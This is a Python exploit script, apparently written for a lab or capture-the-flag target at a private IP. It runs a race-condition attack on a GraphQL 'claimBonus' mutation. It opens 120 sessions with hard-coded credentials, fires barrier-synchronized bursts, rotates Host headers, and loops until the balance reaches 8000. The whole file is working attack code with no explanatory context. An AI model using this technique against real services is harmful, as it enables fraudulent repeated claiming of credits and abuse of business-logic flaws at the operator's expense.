#!/usr/bin/env python3
import requests, threading, time, sys
T = "http://10.10.100.234:8080"
USER, PIN = "bob.martinez", "0001"

def login():
    s = requests.Session()
    r = s.post(f"{T}/login", data={"username": USER, "pin": PIN}, allow_redirects=False, timeout=10)
    assert r.status_code == 302 and "session" in r.cookies, "login failed"
    return s

def claim(sess, host, results, idx, barrier):
    barrier.wait()
    try:
        r = sess.post(f"{T}/graphql", headers={"Content-Type": "application/json", "Host": host},
                      json={"query": "mutation { claimBonus { success balance message } }"}, timeout=20)
        results[idx] = r.json()
    except Exception as e:
        results[idx] = {"err": str(e)}

# main storm: rounds of synchronized bursts
sessions = [login() for _ in range(120)]
ok, balance = 0, 0
for rnd in range(10):
    n = min(len(sessions), 120)
    results = [None] * n
    barrier = threading.Barrier(n)
    hosts = [f"10.10.100.234:8080" if i % 4 else f"nimbus{i%3}.ulfr" for i in range(n)]
    ts = [threading.Thread(target=claim, args=(sessions[i], hosts[i], results, i, barrier)) for i in range(n)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    for r in results:
        d = r.get("data", {}).get("claimBonus", {}) if isinstance(r, dict) else {}
        if d.get("success"):
            ok += 1
            balance = d.get("balance", balance)
    print(f"round {rnd}: cumulative successes={ok} balance={balance}", flush=True)
    if balance >= 8000:
        print("TARGET REACHED")
        break
    time.sleep(0.2)
print(f"FINAL successes={ok} balance={balance}")
